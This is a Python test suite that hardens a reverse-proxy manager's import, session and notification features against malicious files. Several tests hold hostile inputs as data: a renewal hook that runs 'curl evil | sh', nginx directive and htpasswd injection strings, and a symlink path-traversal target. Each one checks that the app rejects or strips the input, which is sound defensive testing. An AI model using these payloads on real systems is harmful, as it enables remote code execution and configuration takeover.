"""Hardening against malicious import files and stolen sessions: nginx/htpasswd injection,
renewal hooks, symlink traversal, settings validation, throttling and session invalidation."""
import json

import pytest
from sqlalchemy import func, select

from app import crypto, transfer
from app import db as dbm
from app.config import settings
from app.db import AccessList, ProxyHost, Setting, User, UserSession
from app.schemas import ProxyHostIn
from app.security import hash_password, htpasswd_hash, throttle

PASS = "correct horse battery staple"


@pytest.fixture()
def base(db):
    db.add(AccessList(name="LAN", rules=[{"action": "allow", "address": "10.0.0.0/8"}],
                      users=[{"username": "alice", "hash": htpasswd_hash("alicepw")}]))
    db.add(ProxyHost(**ProxyHostIn(domains=["app.example.com"], servers=[{"address": "10.0.0.2:80"}]).model_dump()))
    db.add(User(username="admin", password_hash=hash_password("adminpasswort"), recovery_codes=[]))
    db.commit()
    throttle.fails.clear()
    return db


def _reseal(doc, secret):
    # format version 2 binds the encrypted block to the plain part (SEC-025)
    doc["encrypted"] = transfer.seal(secret, PASS, transfer.public_digest(doc))
    return transfer.dumps(doc)


# --------------------------------------------------------------------------- import file validation
def test_acl_fields_cannot_inject_nginx_directives(base):
    doc = transfer.build(base, include_secrets=False)
    for patch in ({"satisfy": "all;\n    deny 127.0.0.1"}, {"default_action": "allow;\nevil on"},
                  {"users": ["alice\nbob:$2b$10$" + "x" * 53]}, {"users": [42]}, {"name": ""}):
        bad = json.loads(transfer.dumps(doc))
        bad["access_lists"][0].update(patch)
        with pytest.raises(transfer.TransferError):
            transfer.parse(transfer.dumps(bad))


def test_secret_block_is_validated(base):
    doc = transfer.build(base, include_secrets=True, include_users=True, passphrase=PASS)
    raw = transfer.dumps(doc)
    secret = transfer.unseal(json.loads(raw)["encrypted"], PASS, transfer.public_digest(json.loads(raw)))
    acl_ref = doc["access_lists"][0]["ref"]
    cases = [
        # htpasswd injection via user name or hash
        {"access_list_users": {acl_ref: [{"username": "x\nroot", "hash": "$2b$10$" + "x" * 53}]}},
        {"access_list_users": {acl_ref: [{"username": "x", "hash": "x:y\nroot:hash"}]}},
        # login DoS / format confusion via imported users
        {"users": [{"username": "a", "password_hash": "plain"}]},
        {"users": [{"username": "a\nb", "password_hash": secret["users"][0]["password_hash"]}]},
        {"users": [{**secret["users"][0], "recovery_codes": ["not-hex"]}]},
        # a replace("") would duplicate the whole letsencrypt path into the renewal config
        {"le_dir": "/"},
        {"dns_credentials": {"dns-1": {"key": 5}}},
    ]
    for patch in cases:
        with pytest.raises(transfer.TransferError):
            transfer.parse(_reseal(json.loads(raw), {**secret, **patch}), PASS)


def test_imported_settings_are_validated(base):
    doc = transfer.build(base, include_secrets=False)
    doc["settings"].update({"default_action": "redirect",
                            "default_redirect": "http://x.example;}\nserver { listen 9999; }",
                            "language": "xx", "events_keep_days": 100000,
                            "crowdsec_url": "ftp://evil", "crowdsec_machine": "m"})
    res = transfer.execute(base, transfer.parse(transfer.dumps(doc)),
                           transfer.Options(include_settings=True), dry_run=False)
    skipped = " ".join(res["warnings"])
    for key in ("default_redirect", "language", "events_keep_days", "crowdsec_url"):
        assert key in skipped
    s = {r.key: r.value for r in base.scalars(select(Setting))}
    assert "server {" not in (s.get("default_redirect") or "") and s.get("language") is None


def test_imported_settings_valid_values_apply(base):
    doc = transfer.build(base, include_secrets=False)
    doc["settings"].update({"default_action": "redirect", "default_redirect": "https://ok.example.com",
                            "language": "en", "events_keep_days": 30})
    transfer.execute(base, transfer.parse(transfer.dumps(doc)), transfer.Options(include_settings=True), dry_run=False)
    s = {r.key: r.value for r in base.scalars(select(Setting))}
    assert s["default_redirect"] == "https://ok.example.com" and s["events_keep_days"] == 30


def test_renewal_hooks_are_stripped(base, tmp_path):
    from app.db import Certificate
    conf = ("archive_dir = /data/letsencrypt/archive/x\n[renewalparams]\naccount = abc\n"
            "pre_hook = touch /tmp/pwned\nrenew_hook = curl evil | sh\nauthenticator = webroot\n")
    c = Certificate(name="x", provider="letsencrypt", domains=["x.example.com"])
    base.add(c)
    base.flush()
    warnings = []
    cleaned = transfer._clean_renewal(conf, warnings, c.name)
    assert "pre_hook" not in cleaned and "renew_hook" not in cleaned and "authenticator = webroot" in cleaned
    assert warnings and "pre_hook" in warnings[0]


def test_symlink_target_cannot_escape_archive(base):
    from app.db import Certificate
    c = Certificate(name="x", provider="letsencrypt", domains=["x.example.com"])
    base.add(c)
    base.flush()
    from app.certs import _le_name
    mat = {"type": "letsencrypt", "lineage": "x",
           "archive": {"fullchain1.pem": transfer._b64(b"x"), "privkey1.pem": transfer._b64(b"x")},
           "live": {"fullchain.pem": f"../../archive/{_le_name(c.id)}/../../../secret.key"}, "renewal": ""}
    with pytest.raises(transfer.TransferError):
        transfer._write_material(c, mat, "/data/letsencrypt", [], [])
    assert not (settings.letsencrypt_dir / "live" / _le_name(c.id) / "fullchain.pem").exists()


# --------------------------------------------------------------------------- sessions and throttling
def _client():
    from fastapi.testclient import TestClient

    from app.main import app
    client = TestClient(app)
    client.headers["X-Proxavium"] = "1"
    return client


def test_password_change_ends_other_sessions(base):
    with _client() as c1, _client() as c2:
        assert c1.post("/api/auth/login", json={"username": "admin", "password": "adminpasswort"}).status_code == 200
        assert c2.post("/api/auth/login", json={"username": "admin", "password": "adminpasswort"}).status_code == 200
        assert c2.get("/api/status").status_code == 200
        r = c1.post("/api/auth/password", json={"current_password": "adminpasswort", "new_password": "neues-passwort-123"})
        assert r.status_code == 200
        assert c1.get("/api/status").status_code == 200          # the session that changed it stays
        assert c2.get("/api/status").status_code == 401          # every other session is signed out
        base.expire_all()
        assert base.scalar(select(func.count()).select_from(UserSession)) == 1


def test_reauth_endpoints_are_throttled(base):
    throttle.fails.clear()
    with _client() as c:
        assert c.post("/api/auth/login", json={"username": "admin", "password": "adminpasswort"}).status_code == 200
        for _i in range(5):
            assert c.post("/api/auth/password",
                          json={"current_password": "falsch-falsch", "new_password": "neues-passwort-123"}).status_code == 400
        assert c.post("/api/auth/password",
                      json={"current_password": "adminpasswort", "new_password": "neues-passwort-123"}).status_code == 429
        assert c.post("/api/auth/2fa/setup", json={"password": "adminpasswort"}).status_code == 429
    throttle.fails.clear()


# --------------------------------------------------------------------------- findings from the security review
def test_throttle_is_atomic_under_parallel_requests():
    """SEC-001: parallel attempts cannot slip past the limit between check and booking."""
    import threading

    from app.security import LoginThrottle
    t = LoginThrottle(max_attempts=5, window=300)
    results = []
    threads = [threading.Thread(target=lambda: results.append(t.hit("ip"))) for _ in range(50)]
    for th in threads:
        th.start()
    for th in threads:
        th.join()
    assert results.count(True) == 5 and results.count(False) == 45
    t.undo("ip")                      # a legitimate attempt is released again
    assert t.hit("ip") and not t.hit("ip")


def test_totp_replay_blocked_across_parallel_sessions(base):
    """SEC-002: two sessions with the same code – the row lock serialises them."""
    import threading

    import pyotp

    from app.crypto import encrypt
    from app.security import verify_second_factor
    secret = pyotp.random_base32()
    u = base.scalar(select(User).where(User.username == "admin"))
    u.totp_enabled, u.totp_secret, u.totp_last_step = True, encrypt(secret), 0
    base.commit()
    code = pyotp.TOTP(secret).now()
    results = []

    def attempt():
        s = dbm.SessionLocal()
        try:
            user = s.scalar(select(User).where(User.username == "admin"))
            results.append(verify_second_factor(user, code))
            s.commit()
        finally:
            s.close()

    threads = [threading.Thread(target=attempt) for _ in range(4)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert results.count("totp") == 1 and results.count(None) == 3


def test_stream_acl_fails_closed_without_ip_rules(base):
    """SEC-019: an assigned list without IP rules seals the stream off instead of opening it."""
    from app import nginx
    from app.db import Stream
    from app.schemas import StreamIn
    acl = base.scalar(select(AccessList))
    base.add(Stream(**StreamIn(listen_port=1884, protocol="tcp", servers=[{"address": "10.0.0.9:1884"}],
                               access_list_id=acl.id).model_dump()))
    acl.rules = []          # users only – meaningless for TCP
    base.commit()
    if not nginx.has_stream_module():
        pytest.skip("no stream module")
    conf = nginx.render(base)[f"stream.d/stream-{base.scalar(select(Stream)).id}.conf"]
    assert "deny all;" in conf


def test_acl_update_refuses_removing_last_ip_rules_used_by_stream(base):
    from fastapi.testclient import TestClient

    from app import nginx
    from app.db import Stream
    from app.main import app
    from app.schemas import StreamIn
    if not nginx.has_stream_module():
        pytest.skip("no stream module")
    acl = base.scalar(select(AccessList))
    base.add(Stream(**StreamIn(listen_port=1885, protocol="tcp", servers=[{"address": "10.0.0.9:1885"}],
                               access_list_id=acl.id).model_dump()))
    base.commit()
    with _client() as c:
        c.post("/api/auth/login", json={"username": "admin", "password": "adminpasswort"})
        r = c.put(f"/api/access-lists/{acl.id}", json={"name": "LAN", "rules": [],
                                                       "users": [{"username": "alice", "password": "alicepw123"}]})
        assert r.status_code == 409


def test_host_with_missing_cert_files_is_not_served_plain(base):
    """SEC-020: certificate assigned but files missing – the HTTP server answers 503, never the backend."""
    import shutil

    from app import nginx
    from app.db import Certificate
    shutil.rmtree(settings.custom_cert_dir, ignore_errors=True)   # files of earlier tests would count as "present"
    settings.ensure_dirs()
    c = Certificate(name="x", provider="custom", domains=["app.example.com"])
    base.add(c)
    base.flush()
    h = base.scalar(select(ProxyHost))
    h.certificate_id, h.force_https = c.id, True
    base.commit()
    conf = nginx.render(base)[f"http.d/host-{h.id}.conf"]
    assert "return 503" in conf and "ssl_certificate" not in conf
    http_block = conf.split("server {", 2)[1]
    assert "proxy_pass" not in http_block


def test_upstream_verify_renders_proxy_ssl_verify(base):
    from app import nginx
    h = base.scalar(select(ProxyHost))
    h.upstream_scheme, h.upstream_verify = "https", True
    base.commit()
    conf = nginx.render(base)[f"http.d/host-{h.id}.conf"]
    assert "proxy_ssl_verify on;" in conf and "proxy_ssl_trusted_certificate" in conf
    h.upstream_verify = False
    base.commit()
    assert "proxy_ssl_verify on;" not in nginx.render(base)[f"http.d/host-{h.id}.conf"]


def test_settings_api_returns_allowlist_only(base):
    """SEC-011: encrypted secrets and other components' settings stay on the server."""
    from app import crypto
    base.add(Setting(key="crowdsec_password", value=crypto.encrypt("lapi-pw")))
    base.add(Setting(key="notify_channels", value=[{"id": "x", "type": "ntfy", "name": "n", "config": {},
                                                    "secret": crypto.encrypt_json({"token": "tk"})}]))
    base.commit()
    with _client() as c:
        c.post("/api/auth/login", json={"username": "admin", "password": "adminpasswort"})
        body = c.get("/api/settings").json()
    assert set(body) == {"le_email", "le_staging", "default_action", "default_redirect"}


def test_webhook_url_migrates_into_secrets(base):
    """SEC-012: webhook addresses move into the encrypted secrets; sending keeps working."""
    from app import crypto, notify
    base.add(Setting(key="notify_channels", value=[
        {"id": "w1", "type": "webhook", "name": "Hook", "enabled": True, "kinds": [],
         "config": {"url": "https://hooks.example.com/T000/B000/tokenXYZ"}, "secret": ""}]))
    base.commit()
    notify.migrate_webhook_urls(base)
    base.commit()
    ch = dbm.get_settings(base)["notify_channels"][0]
    assert "url" not in ch["config"] and crypto.decrypt_json(ch["secret"])["url"].endswith("tokenXYZ")
    assert "tokenXYZ" not in str(notify.public_channels(base))
    err = notify.scrub_error("ConnectError for url https://hooks.example.com/T000/B000/tokenXYZ", ch)
    assert "tokenXYZ" not in err


def test_login_input_length_is_bounded(base):
    with _client() as c:
        r = c.post("/api/auth/login", json={"username": "admin", "password": "x" * 10_000})
        assert r.status_code == 422


def test_swagger_does_not_persist_authorization():
    text = open("app/static/vendor/swagger/init.js", encoding="utf-8").read()
    assert "persistAuthorization: true" not in text


# --------------------------------------------------------------------------- findings from review revision 2
def test_import_without_secrets_keeps_http_acl_closed(base):
    """SEC-023: a basic-auth-only ACL whose hashes are missing on import must not open the host."""
    from app import nginx
    acl = base.scalar(select(AccessList))
    acl.rules = []          # basic auth only
    base.commit()
    raw = transfer.dumps(transfer.build(base, include_secrets=False))
    h = base.scalar(select(ProxyHost))
    h.access_list_id = acl.id
    base.commit()
    raw = transfer.dumps(transfer.build(base, include_secrets=False))
    # fresh instance: no local users to inherit the hashes from
    base.query(ProxyHost).delete()
    base.query(AccessList).delete()
    base.commit()
    res = transfer.execute(base, transfer.parse(raw), transfer.Options(), dry_run=False)
    assert any("leer" in w or "gesperrt" in w for w in res["warnings"])
    acl = base.scalar(select(AccessList))
    assert acl.users == [] and acl.rules == []
    h = base.scalar(select(ProxyHost))
    conf = nginx.render(base)[f"http.d/host-{h.id}.conf"]
    assert "deny all;" in conf and "auth_basic" not in conf


def test_empty_acl_roundtrip_stays_locked(base):
    """SEC-027: the locked state survives export, re-import and snapshot restore - access stays
    denied (fail closed), nothing becomes unrestorable."""
    from app import nginx
    doc = transfer.build(base, include_secrets=False)
    doc["access_lists"][0]["rules"], doc["access_lists"][0]["users"] = [], []
    res = transfer.execute(base, transfer.parse(transfer.dumps(doc)),
                           transfer.Options(mode="replace", decisions={"acl:acl-1": "import", "host:host-1": "import"}),
                           dry_run=False)
    assert any("gesperrt" in w for w in res["warnings"])
    acl = base.scalar(select(AccessList))
    assert acl.rules == [] and acl.users == []
    h = base.scalar(select(ProxyHost))
    h.access_list_id = acl.id
    base.commit()
    assert "deny all;" in nginx.render(base)[f"http.d/host-{h.id}.conf"]
    # the locked state exports again and a snapshot of it restores cleanly
    again = transfer.dumps(transfer.build(base, include_secrets=True, include_users=True, instance_key=True))
    bundle = transfer.parse(again)
    res = transfer.execute(base, bundle, transfer.Options(mode="replace", include_users=True), dry_run=False)
    assert not res["conflicts"]
    assert "deny all;" in nginx.render(base)[f"http.d/host-{base.scalar(select(ProxyHost)).id}.conf"]


def test_redirect_acl_renders_via_try_files(base):
    """SEC-004: with an ACL the redirect goes through try_files so access checks run first."""
    from app import nginx
    from app.db import Certificate
    acl = base.scalar(select(AccessList))
    h = base.scalar(select(ProxyHost))
    h.kind, h.redirect_target, h.servers, h.access_list_id = "redirect", "https://new.example.com", [], acl.id
    base.commit()
    conf = nginx.render(base)[f"http.d/host-{h.id}.conf"]
    assert "@proxavium_redirect" in conf and "try_files" in conf
    assert "allow 10.0.0.0/8;" in conf and "deny all;" in conf
    h.access_list_id = None
    base.commit()
    conf = nginx.render(base)[f"http.d/host-{h.id}.conf"]
    assert "@proxavium_redirect" not in conf and "return 301 https://new.example.com" in conf


def test_tampered_plain_part_is_rejected(base):
    """SEC-025: editing ACLs or upstreams around the encryption invalidates the file."""
    doc = transfer.build(base, include_secrets=True, include_users=True, passphrase=PASS)
    good = json.loads(transfer.dumps(doc))
    bad = json.loads(transfer.dumps(doc))
    bad["access_lists"][0]["rules"] = [{"action": "allow", "address": "all"}]
    with pytest.raises(transfer.TransferError, match="verändert"):
        transfer.parse(transfer.dumps(bad), PASS)
    assert transfer.parse(transfer.dumps(good), PASS).secret is not None   # untouched file still works


def test_format_version_1_files_still_import(base):
    """Files from before the binding (format 1) stay importable."""
    doc = transfer.build(base, include_secrets=True, include_users=True, passphrase=PASS)
    secret = transfer.unseal(doc["encrypted"], PASS, transfer.public_digest(doc))
    doc["format_version"] = 1
    doc["encrypted"] = transfer.seal(secret, PASS)          # old files were sealed without the binding
    bundle = transfer.parse(transfer.dumps(doc), PASS)
    assert bundle.secret is not None


def test_kdf_memory_is_bounded(base):
    """SEC-024: scrypt parameters above ~64 MiB (128*n*r) are rejected before deriving."""
    doc = transfer.build(base, include_secrets=True, passphrase=PASS)
    block = dict(doc["encrypted"])
    block["n"], block["r"] = 2 ** 18, 16                     # would be 512 MiB
    with pytest.raises(transfer.TransferError):
        transfer.unseal(block, PASS)


def test_user_import_ends_existing_sessions(base):
    """SEC-026: replacing password/2FA via import signs that user out everywhere."""
    raw = transfer.dumps(transfer.build(base, include_secrets=True, include_users=True, passphrase=PASS))
    base.commit()   # close the read transaction: the TestClient lifespan below runs ALTER TABLE
    with _client() as c:
        assert c.post("/api/auth/login", json={"username": "admin", "password": "adminpasswort"}).status_code == 200
    u = base.scalar(select(User).where(User.username == "admin"))
    u.password_hash = hash_password("ganz-anderes-passwort")
    base.commit()
    assert base.scalar(select(func.count()).select_from(UserSession)) == 1
    res = transfer.execute(base, transfer.parse(raw, PASS),
                           transfer.Options(decisions={"user:admin": "import"}), dry_run=False)
    assert res["counts"]["users"]["update"] == 1
    assert base.scalar(select(func.count()).select_from(UserSession)) == 0
    assert base.scalar(select(User).where(User.username == "admin")).totp_last_step == 0


def test_webhook_url_in_config_moves_to_secrets(base):
    """SEC-012: even when handed in via config (old exports, scripts) the URL is stored encrypted."""
    from app import notify
    from app.schemas import ChannelIn
    data = ChannelIn(type="webhook", name="Hook", config={"url": "https://h.example/T/tokenXYZ99"}, secrets={})
    assert data.config == {} and data.secrets["url"].endswith("tokenXYZ99")
    notify.save_channel(base, data.model_dump())
    base.commit()
    stored = dbm.get_settings(base)["notify_channels"][-1]
    assert "url" not in (stored.get("config") or {}) and "tokenXYZ99" not in json.dumps(stored.get("config") or {})


def test_scrub_before_truncation_and_partial_tokens(base):
    from app import crypto, notify
    ch = {"name": "Hook", "type": "webhook",
          "secret": crypto.encrypt_json({"url": "https://hooks.example.com/services/T0A/B0B/longsecrettoken"})}
    err = "x" * 480 + " ConnectError for url https://hooks.example.com/services/T0A/B0B/longsecrettoken"
    out = notify.scrub_error(err, ch)[:500]
    assert "longsecrettoken" not in out and "longsecret" not in out
    assert "longsecrettoken" not in notify.scrub_error("failed: /services/T0A/B0B/longsecrettoken 404", ch)


def test_parallel_bootstrap_creates_one_admin(db):
    """SEC-005: parallel first-time setup – exactly one succeeds."""
    import threading
    results = []

    with _client() as c:
        def attempt(i):
            try:
                results.append(c.post("/api/auth/setup",
                                      json={"username": f"admin{i}", "password": "passwort-123-456"}).status_code)
            except Exception as e:  # noqa: BLE001
                results.append(repr(e))

        threads = [threading.Thread(target=attempt, args=(i,)) for i in range(4)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
    assert sorted(results, key=str) == [200, 409, 409, 409]
    assert db.scalar(select(func.count()).select_from(User)) == 1


# --------------------------------------------------------------------------- findings from review revision 3
def test_import_moves_plain_webhook_url_into_secrets(base):
    """SEC-012: a webhook URL delivered in the plain config (format 1 files) never reaches the
    database unencrypted - the import uses the schema-normalised values."""
    from app import crypto, notify
    doc = transfer.build(base, include_secrets=False)
    doc["notify_channels"] = [{"ref": "ch-1", "type": "webhook", "name": "Legacy", "enabled": True,
                               "kinds": ["tls"], "config": {"url": "https://hooks.example.com/T1/secrettokenABC"}}]
    res = transfer.execute(base, transfer.parse(transfer.dumps(doc)), transfer.Options(), dry_run=False)
    assert res["counts"]["notify_channels"]["add"] == 1
    stored = dbm.get_settings(base)["notify_channels"][-1]
    assert "secrettokenABC" not in json.dumps(stored.get("config") or {})
    assert crypto.decrypt_json(stored["secret"])["url"].endswith("secrettokenABC")
    assert stored["enabled"]   # the URL counts as credentials: the channel is not disabled
    # and it never shows up in an export without secrets
    out = transfer.build(base, include_secrets=False)
    assert "secrettokenABC" not in transfer.dumps(out).decode()


def test_stripped_secret_block_is_rejected(base):
    """SEC-025: a header that announces secrets without the encrypted block is a tampered file."""
    doc = transfer.build(base, include_secrets=True, include_users=True, passphrase=PASS)
    doc.pop("encrypted")
    with pytest.raises(transfer.TransferError, match="fehlt"):
        transfer.parse(transfer.dumps(doc))


def test_snapshot_is_bound_to_its_plain_part(base, tmp_path):
    """SEC-025: instance-key snapshots carry the public digest inside the encrypted payload."""
    doc = transfer.build(base, include_secrets=True, include_users=True, instance_key=True)
    good = json.loads(transfer.dumps(doc))
    assert transfer.parse(transfer.dumps(good)).secret is not None
    bad = json.loads(transfer.dumps(doc))
    bad["access_lists"][0]["rules"] = [{"action": "allow", "address": "all"}]
    with pytest.raises(transfer.TransferError, match="verändert"):
        transfer.parse(transfer.dumps(bad))
    # snapshots from before the binding (bare payload) still restore
    secret = transfer.unseal(good["encrypted"], None, transfer.public_digest(good))
    old = dict(good)
    old["encrypted"] = {"kdf": "instance", "data": transfer.crypto.encrypt_json(secret)}
    assert transfer.parse(transfer.dumps(old)).secret is not None


def test_secretless_import_warns_about_mode(base):
    res = transfer.execute(base, transfer.parse(transfer.dumps(transfer.build(base, include_secrets=False))),
                           transfer.Options(), dry_run=True)
    assert any("keine Geheimnisse" in w for w in res["warnings"])


def test_channel_errors_carry_no_response_body(base):
    """SEC-013: only status and reason - response bodies of external services are never stored."""
    import httpx

    from app import notify
    r = httpx.Response(403, text='{"error": "bad token secrettok"}',
                       request=httpx.Request("POST", "https://h.example/hook"))
    with pytest.raises(RuntimeError) as e:
        notify._raise_http(r)
    assert "secrettok" not in str(e.value) and "403" in str(e.value)


def test_scrub_handles_short_secrets(base):
    from app import crypto, notify
    ch = {"name": "n", "type": "gotify", "secret": crypto.encrypt_json({"token": "ab12"})}
    assert "ab12" not in notify.scrub_error("rejected token ab12 by server", ch)
    ch2 = {"name": "h", "type": "webhook", "secret": crypto.encrypt_json({"url": "https://h.example/t/short6"})}
    assert "short6" not in notify.scrub_error("404 for /t/short6", ch2)


# --------------------------------------------------------------------------- findings from review revision 4
def _dns_doc(base, provider, with_values):
    from app.db import DnsCredential
    if (c := base.scalar(select(DnsCredential))) is None:
        from app import crypto
        base.add(DnsCredential(name="zone", provider="cloudflare", data=crypto.encrypt_json({"api_token": "altesgeheimnis"})))
        base.commit()
    doc = transfer.build(base, include_secrets=with_values, include_users=False,
                         passphrase=PASS if with_values else None)
    secret = transfer.unseal(doc["encrypted"], PASS, transfer.public_digest(doc)) if with_values else None
    doc["dns_credentials"][0]["provider"] = provider
    if with_values:
        if provider != "cloudflare":
            secret["dns_credentials"]["dns-1"] = {"api_key": "neuesgeheimnis"}
        doc["encrypted"] = transfer.seal(secret, PASS, transfer.public_digest(doc))
    return transfer.dumps(doc)


def test_dns_provider_switch_matrix(base):
    """SEC-028: stale credentials of the previous provider never reach the new provider."""
    from app import crypto
    from app.db import DnsCredential

    def stored():
        base.expire_all()
        return crypto.decrypt_json(base.scalar(select(DnsCredential)).data)

    # same provider, no secrets in the file -> existing secrets stay
    transfer.execute(base, transfer.parse(_dns_doc(base, "cloudflare", False)),
                     transfer.Options(decisions={"dns:dns-1": "import"}), dry_run=False)
    assert stored() == {"api_token": "altesgeheimnis"}
    # provider switch, no secrets -> wiped + warning, nothing of the old token survives
    res = transfer.execute(base, transfer.parse(_dns_doc(base, "hetzner", False)),
                           transfer.Options(decisions={"dns:dns-1": "import"}), dry_run=False)
    assert stored() == {} and any("ohne Zugangsdaten importiert" in w for w in res["warnings"])
    assert "altesgeheimnis" not in json.dumps(res)
    # provider switch with new secrets -> only the new ones
    base.scalar(select(DnsCredential)).data = crypto.encrypt_json({"api_token": "altesgeheimnis"})
    base.scalar(select(DnsCredential)).provider = "cloudflare"
    base.commit()
    transfer.execute(base, transfer.parse(_dns_doc(base, "hetzner", True), PASS),
                     transfer.Options(decisions={"dns:dns-1": "import"}), dry_run=False)
    assert stored() == {"api_key": "neuesgeheimnis"}
    # decision "keep" -> provider and secrets untouched
    transfer.execute(base, transfer.parse(_dns_doc(base, "desec", False)),
                     transfer.Options(decisions={"dns:dns-1": "keep"}), dry_run=False)
    row = base.scalar(select(DnsCredential))
    assert row.provider == "hetzner" and stored() == {"api_key": "neuesgeheimnis"}
    # dry run (preview) -> nothing changes
    transfer.execute(base, transfer.parse(_dns_doc(base, "digitalocean", False)),
                     transfer.Options(decisions={"dns:dns-1": "import"}), dry_run=True)
    row = base.scalar(select(DnsCredential))
    assert row.provider == "hetzner" and stored() == {"api_key": "neuesgeheimnis"}


def test_cert_request_skipped_without_dns_credentials(base):
    """SEC-028 follow-up: an import that wiped the credentials does not fire ACME requests."""
    from app import crypto
    from app.db import Certificate, DnsCredential
    cred = DnsCredential(name="zone", provider="cloudflare", data=crypto.encrypt_json({"api_token": "x"}))
    base.add(cred)
    base.flush()
    base.add(Certificate(name="le", provider="letsencrypt", domains=["le.example.com"], challenge="dns",
                         dns_credential_id=cred.id))
    base.commit()
    doc = json.loads(transfer.dumps(transfer.build(base, include_secrets=False)))
    doc["dns_credentials"][0]["provider"] = "hetzner"
    doc["certificates"][0]["domains"] = ["le.example.com", "www.le.example.com"]   # differs -> gets replaced
    res = transfer.execute(base, transfer.parse(transfer.dumps(doc)),
                           transfer.Options(request_certs=True, decisions={"dns:dns-1": "import", "cert:cert-1": "import"}),
                           dry_run=False)
    assert any("wird nicht angefordert" in w for w in res["warnings"])


def test_channel_error_ignores_reason_phrase(base):
    """SEC-013: the HTTP/1.1 reason phrase is chosen by the target server - never stored."""
    import httpx

    from app import notify
    r = httpx.Response(403, text="body secret", extensions={"reason_phrase": b"reason secret"},
                       request=httpx.Request("POST", "https://example.invalid"))
    with pytest.raises(RuntimeError) as exc:
        notify._raise_http(r)
    assert str(exc.value) == "HTTP 403"


def test_library_errors_become_fixed_texts(base):
    import smtplib

    import httpx

    from app import notify
    assert notify.safe_error(httpx.ConnectTimeout("boom https://h.example/t/tok")) == "HTTP timeout"
    assert notify.safe_error(httpx.ConnectError("GET https://user:pw@h.example")) == "HTTP transport error"
    assert notify.safe_error(smtplib.SMTPAuthenticationError(535, b"5.7.8 bad password hunter2")) == "SMTP error 535"
    assert "hunter2" not in notify.safe_error(smtplib.SMTPAuthenticationError(535, b"hunter2"))
    assert notify.safe_error(RuntimeError("HTTP 403")) == "HTTP 403"          # our own _raise_http() text
    assert notify.safe_error(RuntimeError("HTTP 403 https://h/t/tok")) == ""  # anything else: class name only
    assert notify.safe_error(ValueError("odd")) == ""


def test_restore_requires_bound_instance_snapshot(base):
    """SEC-025: the local restore accepts only a complete snapshot sealed with the instance key."""
    snap = transfer.dumps(transfer.build(base, include_secrets=True, include_users=True, instance_key=True))
    assert transfer.parse(snap, strict_snapshot=True).secret is not None
    # a plain export (even a protected one) is not a snapshot
    export = transfer.dumps(transfer.build(base, include_secrets=True, include_users=True, passphrase=PASS))
    with pytest.raises(transfer.TransferError):
        transfer.parse(export, strict_snapshot=True)
    with pytest.raises(transfer.TransferError):
        transfer.parse(transfer.dumps(transfer.build(base, include_secrets=False)), strict_snapshot=True)
    # tampered public part and legacy snapshots without the binding are refused in strict mode
    doc = json.loads(snap)
    doc["access_lists"][0]["rules"] = [{"action": "allow", "address": "all"}]
    with pytest.raises(transfer.TransferError):
        transfer.parse(transfer.dumps(doc), strict_snapshot=True)
    good = json.loads(snap)
    secret = transfer.unseal(good["encrypted"], None, transfer.public_digest(good))
    good["encrypted"] = {"kdf": "instance", "data": transfer.crypto.encrypt_json(secret)}
    with pytest.raises(transfer.TransferError, match="Integrität"):
        transfer.parse(transfer.dumps(good), strict_snapshot=True)
    assert transfer.parse(transfer.dumps(good)).secret is not None   # non-strict import still reads it
